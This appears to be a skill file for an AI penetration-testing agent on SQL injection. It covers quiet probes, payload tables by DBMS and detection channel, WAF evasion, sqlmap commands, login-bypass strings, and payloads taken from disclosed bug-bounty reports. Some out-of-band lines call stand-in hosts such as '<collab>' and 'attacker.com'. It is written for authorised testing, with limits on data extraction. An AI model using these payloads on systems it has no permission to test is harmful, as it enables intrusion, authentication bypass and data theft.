---
name: sql-injection
description: SQL injection testing covering union, blind, error-based, and ORM bypass techniques
---

# SQL Injection

SQLi remains one of the most durable and impactful vulnerability classes. Modern exploitation focuses on parser differentials, ORM/query-builder edges, JSON/XML/CTE/JSONB surfaces, out-of-band exfiltration, and subtle blind channels. Treat every string concatenation into SQL as suspect.

## Attack Surface

**Databases**
- Classic relational: MySQL/MariaDB, PostgreSQL, MSSQL, Oracle
- Newer surfaces: JSON/JSONB operators, full-text/search, geospatial, window functions, CTEs, lateral joins

**Integration Paths**
- ORMs, query builders, stored procedures
- Search servers, reporting/exporters

**Input Locations**
- Path/query/body/header/cookie
- Mixed encodings (URL, JSON, XML, multipart)
- Identifier vs value: table/column names (require quoting/escaping) vs literals (quotes/CAST requirements)
- Query builders: `whereRaw`/`orderByRaw`, string templates in ORMs
- JSON coercion or array containment operators
- Batch/bulk endpoints and report generators that embed filters directly

## Detection Channels

**Error-Based**
- Provoke type/constraint/parser errors revealing stack/version/paths

**Boolean-Based**
- Pair requests differing only in predicate truth
- Diff status/body/length/ETag

**Time-Based**
- `SLEEP`/`pg_sleep`/`WAITFOR`
- Use subselect gating to avoid global latency noise

**Out-of-Band (OAST)**
- DNS/HTTP callbacks via DB-specific primitives

## Quiet first probes — prove evaluation before any payload

These look like normal input to a WAF and tell you the value reaches a SQL
expression. Same response as the original value = evaluated.

| Context | Original | Probe | Means |
|---|---|---|---|
| numeric | `id=7` | `id=8-1`, `id=7*1`, `id=(7)` | arithmetic evaluated server-side |
| string, Postgres/Oracle/SQLite | `q=abc` | `q=ab'\|\|'c` | `\|\|` concatenation |
| string, MySQL | `q=abc` | `q=ab' 'c` (adjacent literals) | MySQL literal concatenation |
| string, MSSQL | `q=abc` | `q=ab'+'c` (send `+` as `%2b`) | `+` concatenation |
| any | `x` | `x'` then `x''` | error / different page, then back to normal = quote breaks and escapes |
| ORDER BY / sort | `sort=name` | `sort=name ASC` vs `sort=name DESC`, `sort=1`, `sort=(SELECT 1)` | identifier context, no quotes needed |

The concatenation probe also names the DBMS before you send a single
DBMS-specific function.

## Payload Tables — per detection channel

Every payload states its channel and what confirms it. `CANARY` is a per-test
unique token; comment styles differ per DBMS and are noted inline. `--` must be
followed by a space in MySQL, so the portable form is `-- -`.

### Boolean differential — the reliable oracle

Send both, compare status/length/ETag. A differential is the proof; error text is
a bonus.

| DBMS | True | False |
|---|---|---|
| generic string | `' AND 1=1-- -` | `' AND 1=2-- -` |
| numeric | ` AND 1=1` | ` AND 1=2` |
| MySQL | `' AND 1=1#` | `' AND 1=2#` |
| Oracle | `' AND 1=1--` | `' AND 1=2--` |
| ORDER BY (MySQL) | `sort=IF(1=1,name,price)` | `sort=IF(1=2,name,price)` — row order flips |
| ORDER BY (any) | `sort=(CASE WHEN 1=1 THEN name ELSE price END)` | `... 1=2 ...` |
| LIKE / search | `q=a%' AND 1=1 AND '%'='` | `q=a%' AND 1=2 AND '%'='` |
| MSSQL | `' AND 1=1--` | `' AND 1=2--` |
| Postgres | `' AND 1=1--` | `' AND 1=2--` |

### Error-based — when errors are surfaced

| DBMS | Payload | Leaks |
|---|---|---|
| MySQL | `' AND extractvalue(1,concat(0x7e,(SELECT version())))-- -` | version in `XPATH syntax error: '~x'` |
| MySQL | `' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT table_name FROM information_schema.tables LIMIT 1),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -` | duplicate-entry leak |
| Postgres | `' AND 1=CAST((SELECT current_database()) AS NUMERIC)-- -` | `invalid input syntax for type numeric: "dbname"` |
| MSSQL | `' AND 1=CONVERT(int,(SELECT @@version))--` | conversion error leaks version |
| Oracle | `' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE ROWNUM=1))--` | `DRG-10800` leaks the banner |
| SQLite | `' AND 1=CAST((SELECT sqlite_version()) AS NUMERIC)--` | `datatype mismatch` with the value |

### Time-based — when responses are otherwise identical

Always pair with a control request; measure the delta, not the latency.

| DBMS | Payload | Delay |
|---|---|---|
| MySQL | `' AND SLEEP(5)-- -` | 5s (per matching row: use `(SELECT 1 FROM (SELECT SLEEP(5))x)` to sleep once) |
| MySQL (sleep blocked) | `' AND BENCHMARK(50000000,MD5('x'))-- -` | CPU-bound, ~2-5s |
| Postgres (no stacking) | `' AND 1=(SELECT 1 FROM pg_sleep(5))--`, `'\|\|pg_sleep(5)--` | 5s |
| Postgres (stacked) | `'; SELECT pg_sleep(5)--` | 5s |
| MSSQL (stacked) | `'; WAITFOR DELAY '0:0:5'--` | 5s |
| MSSQL (no stacking) | `' AND 1=(SELECT COUNT(*) FROM sys.all_objects a, sys.all_objects b)--` | heavy join, seconds |
| Oracle | `' AND dbms_pipe.receive_message(('a'),5)='a'--` | 5s |
| SQLite | `' AND 1=randomblob(500000000)/1000000000--` | heavy, seconds |

### Out-of-band — the strongest single-shot confirmation

| DBMS | Payload | Transport |
|---|---|---|
| MySQL (Windows) | `' AND LOAD_FILE(CONCAT('\\\\\\\\',version(),'.<collab>\\\\a'))-- -` | DNS |
| MSSQL | `'; EXEC master..xp_dirtree '\\\\<collab>\\x'--` | DNS/NTLM |
| Oracle | `' AND UTL_HTTP.request('http://<collab>/'||user)='1'--` | HTTP |
| Postgres | `COPY (SELECT '') TO PROGRAM 'curl http://<collab>/'` | HTTP (superuser) |

### UNION extraction ladder

1. Column count: `ORDER BY N` until it errors — or `' UNION SELECT NULL,NULL,...-- -`
2. Find text columns: replace each NULL with `CANARY` until it echoes
3. Extract: `SELECT table_name FROM information_schema.tables WHERE table_schema=database()`
4. Then `SELECT column_name FROM information_schema.columns WHERE table_name='<t>'`
5. Then the data — one row at a time for evidence, not a bulk dump

### WAF evasion ladder — try in order, stop when one works

Full method (confirm it is the WAF, bisect the blocked token, request-level tricks, per-WAF notes): `exploitation/waf_bypass`.

| Technique | Example |
|---|---|
| inline comment | `UN/**/ION SE/**/LECT` |
| version comments (MySQL) | `/*!50000UNION*//*!50000SELECT*/` |
| case | `uNiOn SeLeCt` |
| double URL-encode | `%2527` |
| whitespace substitution | `UNION%09SELECT`, `UNION%0aSELECT` |
| null byte (legacy) | `%00` before the payload |
| encoding the quote | `'` → `%27` → `%2527` |
| keyword splitting across params | `?q=UNION&q=SELECT` (HPP) |
| JSON operators in SQL (many WAFs do not parse them) | `' OR JSON_EXTRACT('{"a":1}','$.a')=1-- -` (MySQL), `' OR '{"a":1}'::jsonb @> '{"a":1}'::jsonb--` (Postgres) |
| move the payload to another encoding | same parameter as JSON body (`'` for the quote), XML entities (`&#x27;`), or multipart — WAF rules often only decode one; `charset=ibm037` bodies on ASP.NET/IIS |
| no space after a number (MySQL) | `1e0UNION SELECT`, `-1.0UNION SELECT` |

### Second-order — stored now, executed later

The value is safely inserted, then concatenated into a query by another feature:
username used in an admin report, a saved filter or search, a profile field
used in a "similar users" query, an export job, a background sync. Store a
quote-breaking marker (`baz'"<CANARY>`) in every field you can save, then walk
every feature that reads it back (reports, exports, admin views, emails) and
watch for SQL errors or 500s. Confirm with a stored boolean pair (two accounts
or two saved objects, one `' AND '1'='1`, one `' AND '1'='2`) and show the
feature behaves differently. sqlmap: `--second-url=<url that renders it>`.

### Running sqlmap without wasting turns

Full flags: `tooling/sqlmap`. Save the exact request (with cookies and CSRF
token) from the proxy, mark the point with `*`, and narrow it:

```bash
sqlmap -r req.txt -p q --batch --dbms=postgresql --technique=BT --level 3 --risk 1 \
  --random-agent --flush-session --threads 2
# confirmed: minimal evidence only
sqlmap -r req.txt -p q --batch --current-user --current-db --hostname
```

`--risk 3` adds `OR`-based payloads that can update or delete every row in an
UPDATE/DELETE query: never on production. No `--dump`, `--os-shell` or
`--file-write`: prove with metadata, per the proof standard below.

### Authentication bypass — login forms

| Payload | Effect |
|---|---|
| `' OR 1=1-- -` | classic; works on naive concatenation |
| `admin'-- -` | comment out the password check |
| `' OR '1'='1` | no comment needed |
| `') OR 1=1-- -` | parenthesised query |
| `' OR 1=1 LIMIT 1#` | returns one row where many would error |

JSON bodies and Mongo-style operators: `nosql_injection`.
Run login bypass payloads against **your own** username (`<you>'-- -`); the
bare `' OR 1=1` form logs you in as whoever the first row is.

## DBMS Primitives

### MySQL

- Version/user/db: `@@version`, `database()`, `user()`, `current_user()`
- Error-based: `extractvalue()`/`updatexml()` (older), JSON functions for error shaping
- File IO: `LOAD_FILE()`, `SELECT ... INTO DUMPFILE/OUTFILE` (requires FILE privilege, secure_file_priv)
- OOB/DNS: `LOAD_FILE(CONCAT('\\\\',database(),'.attacker.com\\a'))`
- Time: `SLEEP(n)`, `BENCHMARK`
- JSON: `JSON_EXTRACT`/`JSON_SEARCH` with crafted paths; GIS funcs sometimes leak

### PostgreSQL

- Version/user/db: `version()`, `current_user`, `current_database()`
- Error-based: raise exception via unsupported casts or division by zero; `xpath()` errors in xml2
- OOB: `COPY (program ...)` or dblink/foreign data wrappers (when enabled); http extensions
- Time: `pg_sleep(n)`
- Files: `COPY table TO/FROM '/path'` (requires superuser), `lo_import`/`lo_export`
- JSON/JSONB: operators `->`, `->>`, `@>`, `?|` with lateral/CTE for blind extraction

### MSSQL

- Version/db/user: `@@version`, `db_name()`, `system_user`, `user_name()`
- OOB/DNS: `xp_dirtree`, `xp_fileexist`; HTTP via OLE automation (`sp_OACreate`) if enabled
- Exec: `xp_cmdshell` (often disabled), `OPENROWSET`/`OPENDATASOURCE`
- Time: `WAITFOR DELAY '0:0:5'`; heavy functions cause measurable delays
- Error-based: convert/parse, divide by zero, `FOR XML PATH` leaks

### Oracle

- Version/db/user: banner from `v$version`, `ora_database_name`, `user`
- OOB: `UTL_HTTP`/`DBMS_LDAP`/`UTL_INADDR`/`HTTPURITYPE` (permissions dependent)
- Time: `dbms_lock.sleep(n)`
- Error-based: `to_number`/`to_date` conversions, `XMLType`
- File: `UTL_FILE` with directory objects (privileged)

## Extraction notes

- UNION: align types with `CAST`/`CONVERT` (text/json) when a column rejects strings; when UNION is filtered, switch to error-based or blind.
- Blind: branch on one predicate (`ASCII(SUBSTRING(x,i,1))>m`), binary search (7 requests per character), gate delays inside a subquery so only the true branch sleeps: `AND (SELECT CASE WHEN (pred) THEN pg_sleep(1) ELSE 0 END)`.
- Injection in UPDATE/INSERT (profile save, settings): the same channels work, but every request writes — test on your own row only, and never use `OR`-based payloads that widen the `WHERE` of an UPDATE/DELETE.

### ORM and Query Builders

- Dangerous APIs: `whereRaw`/`orderByRaw`, string interpolation into LIKE/IN/ORDER clauses
- Injections via identifier quoting (table/column names) when user input is interpolated into identifiers
- JSON containment operators exposed by ORMs (e.g., `@>` in PostgreSQL) with raw fragments
- Parameter mismatch: partial parameterization where operators or lists remain unbound (`IN (...)`)

### Uncommon Contexts

- ORDER BY/GROUP BY/HAVING with `CASE WHEN` for boolean channels
- LIMIT/OFFSET: inject into OFFSET to produce measurable timing or page shape
- Full-text/search helpers: `MATCH AGAINST`, `to_tsvector`/`to_tsquery` with payload mixing
- XML/JSON functions: error generation via malformed documents/paths

## Bypass Techniques (beyond the WAF ladder above)

- Build blocked strings without quotes: hex `0x61646d696e`, `CHAR(97,100)`, `CHR(97)||CHR(100)`
- Hide payload shape in subselects, derived tables, CTEs (`WITH`), lateral joins
- Unicode normalization (NFKC) when the app normalizes after the WAF: fullwidth `＇` → `'`

## Testing Methodology

1. **Query shape** — SELECT/INSERT/UPDATE/DELETE; value vs identifier (ORDER BY, column names) context.
2. **Quiet probe** — arithmetic or concatenation equivalence (table above).
3. **Oracle** — boolean pair first, then error, then time, then OAST.
4. **Metadata only** — version, current user, database name, one table count; then stop and report.

## False Positives

- Generic errors unrelated to SQL parsing or constraints
- Static response sizes due to templating rather than predicate truth
- Artificial delays from network/CPU unrelated to injected function calls
- Parameterized queries with no string concatenation, verified by code review

## Pro Tips

1. Normalize responses (length/ETag/digest) before diffing; dynamic pages hide a boolean oracle in noise.
2. Treat ORMs as thin wrappers: raw fragments (`whereRaw`, `orderByRaw`, sort/filter params) are where SQLi survives in modern apps.
3. Headers, cookies, tracking ids and export/report filters are injected far more often than search boxes, which everyone tests.
4. Retest fixed reports and their siblings (same parameter on another endpoint, another API version).

## Real-world patterns

`search_disclosed_reports(query="sql injection <location>", vuln_class="sql_injection")`, e.g. `query="cookie"`, `query="user-agent"`, `query="graphql"`, `query="order by"`:

- GSA/data.gov #297478 — SQL injection via the User-Agent header.
- MTN #761304 — SQL injection in a cookie parameter.
- Grab #273946 — SQL injection on drivegrab.com ($4,500); inDrive #2051931 — blind SQLi on id.indrive.com ($4,134).
- HackerOne #435066 — SQL injection in a GraphQL endpoint through an embedded-form UUID parameter.
- Acronis #1224660 — bypass of an earlier SQLi fix (#1109311) — always retest fixes.

### From the disclosed-report library

Patterns the highest-paid public reports in this class share (query `search_disclosed_reports` for the full write-ups):

- **Plugins and microsites.** CMS plugin AJAX handlers and campaign/promo microsites on company domains.
- **Marketing links.** Tracking and unsubscribe links in marketing email (`user_id=`).
- **Headers stored in the database.** `User-Agent`, `Referer`, `X-Forwarded-For` written to analytics tables.
- **Confirm with arithmetic timing.** `sleep(2*3)` vs `sleep(6)`, `sleep(0)` baselines — triagers accept consistent arithmetic timing without data extraction.

## Proof standard (Baz)

- Boolean or time differential pair (true/false or 0 s/5 s, three runs), then minimal data: `version()`, `current_user`, database name, a table **count** — per `exploitation/post_exploitation` database rules.
- sqlmap output is supporting evidence, not proof: reproduce the key request by hand in `evidence_steps`.
- The two requests must differ only in the injected fragment; if a WAF was in the way, show the blocked form and the variant that passed.

## Triage reality

- Rejected: SQL errors without a demonstrated differential, injection only into your own data with no read primitive, "sqlmap says vulnerable" with no reproducible request.
- High/critical: any data read across the database; stacked queries / file write / command execution are critical.
## Tells from disclosed reports
- **Regional, legacy and acquired properties still pay:** PHP endpoints on payment and gaming subdomains (Razer, Zomato, Mail.ru city-mobil, $2–25k).
- **Array and object parameters:** `countryFilter[]` (Valve $25k), `list[]`, JSON filter objects `filter{"id_locality"}`, ORDER BY or sort parameters ("MilestoneFinder order"), LIKE wildcard injection.
- **Hidden inputs:** base64 JSON in an unsubscribe link (`p=` → `user_id`), URL path segments (`/number_trips/1/999 or 1=1--`), cookies (`lang`), headers (User-Agent on data.gov).
- **Non-MySQL dialects:** ClickHouse, Solr, Elasticsearch painless via sort arguments (HackerOne $7k).
- **A signature check before the injection point** (Razer `easy2pay`): find how the signature is computed, then inject.
- **Plugins:** WordPress plugins with unauthenticated `admin-ajax` actions (Formidable Pro shortcode SQLi, Grab $4.5k).
- **SOAP and XML services on odd ports.** Starbucks' Microsoft Dynamics AX web service took SQL in XML elements and exposed accounting and payroll data; a browsable WSDL on a non-standard port led to blind SQLi and then RCE. Find `?wsdl`, `.asmx`, `/services/` and inject inside each XML element (escape `<` as `&lt;` in payloads).
- **Results cached by the leading integer.** Zomato's `item_id` cached on its int value, so `1111-…` kept returning the cached row; varying the leading number made each payload a cache miss ($4.5k). If true and false payloads look identical, change the numeric prefix each time.
- **A weak injection pointing at a strong one.** A Solr `fq` injection in `user_id` was low on its own, but led the team to a boolean SQLi in the same endpoint. When one backend accepts injected syntax, test the same parameter for every other dialect.
- **JSON keys, not just values.** Django's `values()`/`values_list()` on a `JSONField` put a crafted key into a column alias (CVE-2024-42005). APIs that accept `{"fields": {...}}`, dynamic `select`, `group_by` or `order` objects may splice the *key* into SQL.
- **Admin list APIs.** `sort=+type`, `filter={}` and `search=` on admin panels (Acronis, ExpressionEngine `channel_ids`) are rarely hardened because they're "internal". Low-privilege admin roles count.
- **Error-based extraction where UNION fails:** `extractvalue(1,concat(char(126),(select database())))` in MySQL returns the value inside the XPath error (Acronis agent-manager).
- **One polyglot for quoted and numeric contexts.** `'XOR(if(now()=sysdate(),sleep(5*5),0))OR'` works inside a string and bare in a number; the triple-context form wraps it in `/*'...OR'"...OR"*/`, so it fires in a path tag too (data.gov #297478, Acronis #1224660, Serendipity #374027). Prove it with `sleep(5*5*0)` returning at once.
- **Blocked parentheses after a function name.** Akamai let `sleep/*f*/(10)` and `version/*f*/()` through, and the no-space CASE `51-CASE/**/WHEN(LENGTH(version())=10)THEN(SLEEP(6*1))END` (Zomato #403616, #838855). `id=291751-sleep(5)` needs no quote at all (UPchieve #1278928).
- **AWS managed SQLi rule.** `' OR 1=1--` is blocked, but MySQL operators slip past: `alice' || '1' ; && 1<=>0 && 1-1 && 1<=>1 && 1#` (#3591725). Equivalent true and false expressions (`len('12345')=5` vs `2*4*3=8*3`) also build a differential when keywords are filtered (DoD #648346).
- **Cookie and header values are string-equality contexts.** `1'=sleep(10)='1`, or `'=IF(MID(VERSION(),1,1)=5,SLEEP(10),0)='1`, rebalances the quotes without a comment (Zomato #300176, odd-named cookies). In Referer use `'+(select*from(select(sleep(7*7)))a)+'` (DoD #995122, #1018621). XFF with a lone `'` gave SQL Server errors (#115304).
- **Rebalance the trailing quote when the comment is stripped.** Repeat a column: `group_id=1'-IF(1=1,SLEEP(1),0) AND group_id='1` (Starbucks #198292). An email-shaped field takes the payload before the `@`: `' and updatexml(null,concat(0x0a,version()),null)-- -@domain` (DoD #277380).
- **Delay multiplies per row.** A 5 second SLEEP over N rows means N times 5 seconds, so use `sleep(1)` or a subselect (DoD #488795, ok.ru #221757 `-1 or 1=((SELECT 1 FROM (SELECT SLEEP(25))A))`).
- **XML bodies need entity quotes.** Inside XML a bare `'` breaks the document: send `&apos;`, or let sqlmap do it with `--tamper=htmlencode` (Starbucks #531051). Rebuild it with `--tamper=between`, `space2comment` or `commalesslimit` when the WAF or a comma-mangling parser eats spaces, `>` or commas (Grab #273946, DoD #3257171).
- **ORDER BY and sort direction.** The direction slot takes `desc,(select*from(select(sleep(20)))a)` (Concrete CMS #876800); MSSQL takes `1 WAITFOR DELAY '0:0:5'--` as a sort field (DoD #2759243). For a row-order oracle where you own two rows: `CASE id WHEN <own id> THEN 2 ELSE 1 END` (GitLab #298176). An undocumented `order` param merged into a finder's params reaches `reorder()`.
- **Raw WHERE fragments in REST params.** ArcGIS `/MapServer/N/query?where=1=1` vs `1=0`, also `havingClause`, `orderByFields` (DoD #2433970). A JSON param that is a SQL fragment (`X IS NOT NULL AND LENGTH('abc')=3`, 200 vs 500) led to DB2 `SYSIBM.SYSDUMMY1` payloads (IBM #3730301). Data sits behind `window.baseApiUrl` in inline SPA JS: read the bundle for backends that have swagger.
- **Path segments and shadow routes.** `/number_trips/1/999 or 1=1--`, `/commenthistory/ID union select 1,2,@@VERSION#`, `/customerId/732562'/`, a quote right after the leading slash of any path (IBM #1527284: endless redirect vs 500), and the same XOR payload on every directory of a gov site (DoD #3127562). Java DWR calls `/dwr/exec/Svc.method?c0-param0=string:1'` take Oracle SQLi (DoD #214798).
- **Array, JSON and base64 containers.** `brids=["')/**/OR/**/MID(0x<hex>,1,1)/**/LIKE/**/5/**/#"]` (Zomato #301257, 500 vs 200); `data={...}` JSON in GET (intensedebate #1044698); `filter[event]` brackets (DoD #2737595); `groups[]` imploded into `IN()` (ImpressCMS #1081145); nested `{"filters":{"name":...}}` on Oracle (DoD #3257171).
- **Field names and array keys become SQL.** Drupal CVE-2014-3704 turned array keys into placeholder names: `name[0;SQL]=` (#31756). ORM `where` objects take the key as a column: `where["age=25 OR 25="]=25` in typeorm (#319458); Django `Q(**request.json['filters'])`, `annotate(**user_dict)` and `FilteredRelation` aliases (#3335709, #3292573, #3417967 with `$$...$$` dollar quoting against the alias filter). Send odd keys wherever input is spread into kwargs.
- **Prisma and Node APIs are not immune.** A 500 with `P2010 Invalid prisma.queryRaw() invocation` leaked an XPATH error: `/api/organizations/x'or(extractvalue(rand(),concat(0x3a,(select user()))))=1-- aa` (DoD #1626226). npm `sql`/query-builder `limit`/`offset` took `1; drop` (#319465).
- **Error oracles when `=`, `|`, `>` and `<` are filtered.** Oracle: `AND (SELECT 1/(CASE WHEN SYS_CONTEXT('USERENV','DB_NAME') LIKE 'A%' THEN 0 ELSE 1 END) FROM dual) IS NOT NULL` (divide by zero vs normal, DoD #3006666); odd vs even quote counts give ORA-01756 vs ORA-01722 (#519631). Postgres: `AA' OR(cast(version() as date))LIKE'A` prints the value in the cast error (#1489744). MySQL GROUP BY: `' and 1 or 1 GROUP BY CONCAT_WS(0x3a,VERSION(),FLOOR(RAND(0)*2)) HAVING MIN(0) OR 1 -- -` (#186367).
- **Login with no spaces.** `usr='/**/or/**/lastName!='` gave 302 vs 500 when the right column name was guessed, and a `CASE ... THEN 'a' ELSE 1` type error counted rows; sqlmap missed it (DoD #982202). Teavana's partner-ID check fell to `1234' OR 1=1` (#269279).
- **Fingerprint by string builder.** In an ORDER BY or path value, `CHR(97)||CHR(98)` works only on Oracle/PG, `CHAR(97,98)` on MySQL, `CHAR(97)+CHAR(98)` on MSSQL (Starbucks #360539). `@@LANGID` vs `@@nonexisting` splits MSSQL from the rest (DoD #577612); ClickHouse showed itself with `'and UPPER('asd')='ASD'--` (CS Money #1107536); `'1'=='1` suggests SQLite (Khan #319279).
- **Stacked queries inside GraphQL and signup forms.** `1';SELECT 1;SELECT pg_sleep(30);--'` in a URL param feeding GraphQL (#435066); `xxx');(SELECT 4564 FROM PG_SLEEP(5))--` in an invite code (Mozilla #2209130: one quote 500, two quotes 200). MSSQL OOB from a multipart field: `';declare @q varchar(99);set @q='\\<collab>\x'; exec master.dbo.xp_dirtree @q;--` (DoD #272506).
- **Escape from a wrapping transaction.** Where input lands inside `EXPLAIN ANALYZE`, `SELECT 1; ROLLBACK; INSERT ...; --` leaves the transaction; inserting a YAML gadget into a versions table turned it into Ruby RCE when read (HackerOne internal #1663299).
- **Oracle APEX / PL/SQL gateway.** Inject in the parameter *name*: `/pls/apex/f?);OWA_UTIL.CELLSPRINT(:1);--=SELECT banner FROM v$version`; `HTP.PRINT` gives XSS. `1'=1` 500 vs `1''=1` 404 is the oracle (Informatica #178057, #178632 on odd ports).
- **Third-party beacons and admin pages on the main site.** An analytics beacon loaded by the page (`addstats?new=(select*from(select(sleep(5)))a)`) was injectable (Rocket.Chat #433792); WordPress admin-page injections are CSRF-deliverable (Uber #135288, Concrete5 `ccm_order_by_direction=desc;UPDATE ...` #38778). Magic quotes make WP plugin reports informational (#310280).
- **Escaping bugs, not missing escapes.** `addslashes` does not touch backticks, so identifier contexts break: `` x`;create database `vuln `` (ImpressCMS #983710). WordPress `$wpdb->prepare` applied twice reintroduces injection (#179920). Client `maxlength` is no defence: edit the DOM (DoD #419017).
- **Retrieval filters.** When `>` and BETWEEN are blocked use `IN()` retrieval (ghauri); when output retrieval fails use sqlmap `--no-cast` or `--hex` (DoD #692326, #197755).
- **Android content providers.** Exported providers take injection in `selection`/`projection`; drozer `scanner.provider.injection` finds it (Nextcloud, ownCloud $300). Low payouts, but cheap to check.
- **JSON objects into the `sqlstring` escaper.** Node's mysql `sqlstring` expands an object value into `` `key` = value `` pairs, so `{"email":{"email":1},"password":"x"}` turned the login WHERE clause into a tautology (Stripe sample app #1183335). Send objects and arrays where login or lookup APIs expect strings.
- **Triage notes.** Starbucks accepted casual sqlmap proof but downgraded for limited data; show the default main table, a row count and record recency to argue impact. Fix reverts are common, so retest (DoD #348047, #277380). A shared DB across subdomains raises scope (DoD #311922).
